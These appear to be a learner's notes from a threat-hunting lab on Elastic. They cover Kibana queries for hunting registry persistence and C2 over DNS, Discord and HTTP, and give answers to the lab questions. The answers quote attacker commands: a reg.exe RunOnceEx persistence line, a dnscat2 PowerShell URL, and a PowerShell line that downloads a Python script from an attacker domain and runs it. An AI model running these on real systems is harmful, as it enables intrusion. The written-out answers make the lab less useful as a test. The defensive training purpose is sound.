![Alternative way of hunting attempts to modify the registry.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/cbb4d15a05e542a228b3cddbfbe0d21a.png)

This query immediately shows modifications made via `reg.exe`. Note that this approach only captures modifications by `reg.exe` or `powershell.exe`. However, suspicious binaries interacting with the registry can still be hunted by excluding all known good binaries from the query.

**Answer the questions below**

> What is the name of the parent process of the cmd.exe process that executed the scheduled task creation?
> 

powershell.exe

```json
[host.name](http://host.name/): WKSTN-*  AND winlog.event_id: 4698 OR (*schtasks* OR *Register-ScheduledTask*)
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2016.png)

> Using the process ID of the malicious reg.exe execution, what is the value of the process command line used to execute the registry modification?
> 

cmd /c "REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001\Depend /v 1 /d \"C:\Windows\Temp\installer.exe\"" 

```json
[host.name](http://host.name/): WKSTN-* AND  winlog.event_id: 13 AND winlog.channel: "Microsoft-Windows-Sysmon/Operational" AND registry.path: (*CurrentVersion\\Run* OR *CurrentVersion\\Explorer\\User* OR *CurrentVersion\\Explorer\\Shell*)
```

Registry modifications can be identified using Sysmon logs. Filter for the `reg.exe` process, then expand the alert details to retrieve `process.pid`.

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2017.png)

### Task 7 - Tactic: Command and Control

The [Command and Control Tactic (TA0011)(opens in new tab)](https://attack.mitre.org/tactics/TA0011/) involves the methods by which an adversary communicates with compromised systems within a target network. This stage enables attackers to direct or continuously issue remote commands to achieve further objectives, such as internal network compromise. Communication can occur via various channels:

- **Standard network protocols:** Using DNS, ICMP, HTTP/s as communication channels via subdomains or standard web traffic.
- **Known cloud-based services:** Passing traffic through known web applications such as Google Drive, Telegram, and Discord.
- **Encrypted custom HTTP/s server:** Using self-hosted servers with well-groomed domains passing encrypted traffic.

These methods provide a lifeline between the attacker and the infiltrated network, enabling two-way communication for sending commands and receiving data. The common element across all C2 techniques is using a communication channel that typically blends in with regular network traffic, making the hunt for malicious activities more challenging. In this task, we will hunt for three common command and control scenarios using Elastic Stack.

When determining unusual network traffic, it is essential to understand the purpose based on contents, frequency, and direction:

- Egress traffic may indicate suspicious file uploads or connections to a C2 server.
- Ingress traffic may indicate intrusion attempts from external sources.
- Cleartext traffic containing host commands may indicate an established C2 connection.
- High count of connections or bandwidth of encrypted traffic may indicate unusual activity.

**1. Command and Control over DNS:** Adversaries use DNS protocols to establish Command and Control channels by disguising C2 communications as typical DNS queries and responses, bypassing network security measures. We will use the `packetbeat-*` index to hunt for potential C2 over DNS on July 3, 2023. We will also use the `winlogbeat-*` index to correlate DNS queries and identify the malicious process generating them.

Hunt for unusual DNS query patterns based on high count of unique subdomains or unusual query types (MX, CNAME, TXT). Create a visualisation table using Lens with the following configuration:

- Set Table Index (packetbeat), Rows (dns.question.registered_domain and host.name), and Metrics (Unique Count of dns.question.subdomain).
- Use the KQL query: `network.protocol: dns AND NOT dns.question.name: *arpa`

![Lens table view of DNS requests generated by each domain.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/865a9751c4a18147548b8cff01ab6a9a.png)

An unusual domain `golge[.]xyz` queried 2191 unique subdomains, indicating potential C2 over DNS activity from `WKSTN-1`. To investigate further, use the Discover tab with a focused query on this domain:

```json
network.protocol: dns AND NOT dns.question.name: *arpa AND dns.question.registered_domain: golge.xyz AND host.name: WKSTN-1
```

Add the `query` field as a column to see DNS query values.

![Events focused on the domain that generated a large number of unique subdomains via the Discover console.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/8e39190bffa7de54fd56bc460a592b4a.png)

The workstation continuously queries `*[.]golge[.]xyz` using different query types (CNAME, TXT, MX) with hexadecimal subdomains. It also sends DNS requests directly to an unknown nameserver, bypassing configured DNS servers.

![Destination IP of the unusual DNS traffic.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/f603f27024a4c2851fc5f93fde63826f.png)

Correlate this activity on `winlogbeat-*` to identify the process executing DNS requests.

First, select the following fields from the Available Fields panel:

- host.name
- user.name
- process.parent.command_line
- process.name
- process.command_line

**Then, use the following KQL query:**

```json
host.name: WKSTN-1* AND destination.ip: 167.71.198.43 AND destination.port: 53
```

![Process related to the unusual DNS traffic.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/802fcf147063697602bc7fad5ac2e5ae.png)

All connections to `167.71.198.43:53` are generated by `nslookup.exe`. Use `View surrounding documents` to see related events and obtain the command line arguments of the parent process, confirming C2 over DNS activity.

![Details of the processes related to the unusual DNS traffic.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/85da84331a98a93fc99a29c7fc8f606a.png)

**Note:** Packet size (network.bytes field) can also indicate unusual DNS traffic. DNS queries are typically short; C2 over DNS uses subdomains to handle long hex strings. Consider request/response size when determining potential DNS anomalies.

**2. Command and Control over Cloud Applications:** Adversaries use known cloud applications to establish Command and Control channels, disguising C2 communications as typical web connections to legitimate services. We will use the `packetbeat-*` index to hunt for C2 over known cloud applications on July 3, 2023. We will also use the `winlogbeat-*` index to correlate network connections and identify the malicious process.

Create a visualisation table using Lens to identify cloud application domains that workstations do not commonly access:

**First, use the KQL query to filter the data:**

- Use the KQL query: `network.protocol: dns AND NOT dns.question.name: *arpa`

Then, configure the visualization table on the right panel:

- Under the "Rows" section, select:
    - Select field: `dns.question.registered_domain`
    - Number of values: `50`
    - Rank by: `Count of records`
    - Rank direction: `Descending`
- Add another row field: `host.name`
- The table will display the top 50 DNS domains queried by each host, sorted by count in descending order to identify unusual cloud application domains.

![Lens table view of connections made to unusual cloud services.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/d36f34dcc5077e39c9ebc2f47408d5fe.png)

`discord.gg`, a known cloud application, is being used by `WKSTN-1`, indicating threat actors are using it to host C2 traffic. Pivot to `winlogbeat-*` index to identify the associated process:

`host.name: WKSTN-1* AND *discord.gg*`

Add the following fields as columns:

- host.name
- process.executable
- dns.question.name

![Process related to the unusual connection to Discord.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/b645a11f38ee71500d8db738fd313287.png)

Connections to Discord are initiated by `C:\Windows\Temp\installer.exe`. Investigate further by hunting all processes spawned by this binary:

```json
host.name: WKSTN-1* AND winlog.event_id: 1 AND process.parent.executable: "C:\\Windows\\Temp\\installer.exe"
```

Add the following fields as columns:

- host.name
- process.parent.command_line
- process.executable
- process.command_line

![Child processes spawned by the unusual process related to Discord.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/54a2a40ceae8f7e0646bf0233c2ea8b6.png)

`installer.exe` has executed multiple `cmd.exe` commands, confirming C2 over Discord activity.

**3. Command and Control over Encrypted HTTP Traffic:** Attackers use their own C2 domains with custom traffic encryption over HTTP to establish Command and Control. We will use the `packetbeat-*` index to hunt for C2 over encrypted HTTP traffic on July 3, 2023. We will also use the `winlogbeat-*` index to correlate network connections and identify the malicious process.

Hunt for unusual HTTP traffic based on a high count of connections to distinctive domains or high outbound HTTP bandwidth. Create a visualisation table using Lens with the following configuration:

- Set Table Index (packetbeat), Rows (host.name, destination.domain, http.request.method), and Metrics (count).
- Use the KQL query: `network.protocol: http AND network.direction: egress`

![Lens table view of high count of HTTP requests generated by each workstation.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/2e5532368e2226e225401380bb69a597.png)

HTTP connections to `cdn[.]golge[.]xyz` from both workstations are numerous, indicating a continuous C2 connection running for an extended time.

Refine the query to focus on this domain:

- Set the index to `packetbeat-*`.
- Use the KQL query: `host.name: WKSTN-* AND network.protocol: http AND network.direction: egress AND destination.domain: cdn.golge.xyz`

Then, modify the rows to focus on host.name and query fields only:

- Under the "Rows" section, keep the first field:
    - Select function: `Top values`
    - Select field: `host.name`
- For the second row field:
    - Select function: `Top values`
    - Select field: `query`
- Under the "Metrics" section, select: `Count of records`

![Improved view of the Lens table, focusing on the unusual outbound traffic.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/f1a1675f4d83698f52696047561fa1e9.png)

The volume consists of GET requests to 3 .php endpoints. Both workstations access similar endpoints, inferring they use identical malware to establish the C2 connection. Pivot to `winlogbeat-*` index to correlate network activity to associated processes:

`host.name: WKSTN-* AND *cdn.golge.xyz*`

Add the following fields as columns:

- host.name
- process.name
- winlog.event_data.User

![View of all HTTP traffic focused on the unusual domain via the Discover console.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/8fb64e55f142870cc480d204f4a10998.png)

The C2 connection to `cdn[.]golge[.]xyz` was established using a malicious PowerShell command.

**Answer the questions below**

> What is the link downloaded using PowerShell to establish the C2 over DNS?
> 

[https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/dnscat2.ps1](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/dnscat2.ps1)

```json
network.protocol: dns AND NOT [dns.question.name](http://dns.question.name/): *arpa
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2018.png)

table > dns.question.registered_domain , dns.question.subdomain ,  agent.hostname  ****

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2019.png)

We investigated domain `google.xyz` in **Discover**. Save the search query above and create a **Visualization**

```json
network.protocol: dns AND NOT [dns.question.name](http://dns.question.name/): *arpa AND dns.question.registered_domain: golge.xyz AND [host.name](http://host.name/):"WKSTN-1"
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2020.png)

To identify traffic consistently sent to the same destination IP, run the query below:

```json
[host.name](http://host.name/): WKSTN-1* AND destination.ip: 167.71.198.43 AND destination.port: 53
```

select process.name, agent.hostname, destination.ip, process.command_line, process.parent.command_line then click first alert ,click view surrounding documents.

> After investigating C2 over Discord events, what command is used to download the malicious [dev.py](http://dev.py/) Python script?
> 

powershell iwr [http://www.oneedirve.xyz/321c3cf/dev.py](http://www.oneedirve.xyz/321c3cf/dev.py) -outfile C:\Windows\Tasks\[dev.py](http://dev.py/); python3 C:\Windows\Tasks\[dev.py](http://dev.py/)

```json
host.name: WKSTN-* AND *discord*
```

select: process.name, process.command_line,  parent.process.command_line , process.parent_name , destination.ip, dns.question.registered_doamin then click first alert ,click where there is malisious domain under the dns.question.registered_domain section , click view surrounding documents where there is [discord.gg](http://discord.gg) we investigated that installer.exe is process.name

```json
[host.name](http://host.name/): WKSTN-* AND winlog.event_id:1 AND process.parent.executable: *installer.exe*
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2021.png)

> What is the name of the process that is also associated with cdn[.]golge[.]xyz?
> 

update.exe

```yaml
[host.name](http://host.name/): WKSTN-* AND *cdn.golge.xyz*
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2022.png)

### Task 8 - Conclusion

- Understand the attacker's mindset in achieving initial access.
- Correlate succeeding actions executed by an attacker after obtaining a foothold.
- Differentiate suspicious host and network events from benign ones.
- Get acquainted with the MITRE Tactics involved once an attacker gets inside the target organisation.